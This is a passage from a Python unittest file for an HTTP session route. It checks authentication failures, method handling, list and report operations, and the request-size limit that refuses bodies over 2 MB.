            body = {"session_id": "a" * 32, "session": "x" * 43, "op": "list", "args": {}}
            self.assertEqual(post(body, auth=False)[0], 401)
            self.assertEqual(post(body, method="GET")[0], 404)
            self.assertEqual(received, [])
            self.assertEqual(post(body), (200, {"items": [], "next_cursor": None}))
            self.assertEqual(received[-1][0], body)
            self.assertTrue(callable(received[-1][1]))
            status, answer = post({**body, "op": "report"})
            self.assertEqual((status, answer["code"]), (400, "INVALID_REPORT_REASON"))
            # A publish of about 1.5 MB passes the 2 MB route limit; more is refused from the header.
            big = {**body, "op": "publish", "args": {"data": {"blob": "x" * (1536 * 1024)}}}
            self.assertEqual(post(big)[0], 200)
            status, answer = post(b"", claimed_length=2 * 1024 * 1024 + 1)
            self.assertEqual((status, answer["code"]), (413, "REQUEST_TOO_LARGE"))

if __name__ == "__main__":
    unittest.main()
